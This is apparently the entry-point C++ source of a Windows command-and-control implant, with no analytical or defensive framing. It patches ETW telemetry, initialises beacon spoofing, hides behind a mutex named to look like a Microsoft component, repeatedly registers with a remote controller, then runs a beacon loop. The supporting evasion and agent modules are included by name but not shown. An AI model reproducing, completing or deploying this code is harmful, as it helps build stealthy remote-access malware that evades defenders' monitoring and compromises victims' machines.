#include <windows.h>
#include "core/agent.h"
#include "core/AgentConfig.h"
#include "api_resolver/resolver.h"
#include "evasion/patching/etw_patching.h"
#include "evasion/anti-sandbox/antisandbox.h"
#include "evasion/spoof/spoof_beacon.h"

static bool AlreadyRunning() {
    HANDLE h = CreateMutexW(nullptr, FALSE, L"Local\\Microsoft\\InputHost_Mtx");
    if (!h) return false;
    return GetLastError() == ERROR_ALREADY_EXISTS;
}

int main() {

    if (AlreadyRunning()) return 0;

    etwpatching();
    SpoofInit();
    AgentConfig cfg  = GetAgentConfig();
    TargetInfo  info = {};

    bool registered = false;
    for (int i = 0; i < 5; i++) {
        MyString id = RegisterAgent(info, cfg);
        if (!id.empty()) {
            registered = true;
            break;
        }
        Sleep(2000);
    }

    if (!registered) return 1;

    BeaconLoop(cfg);
    return 0;
}
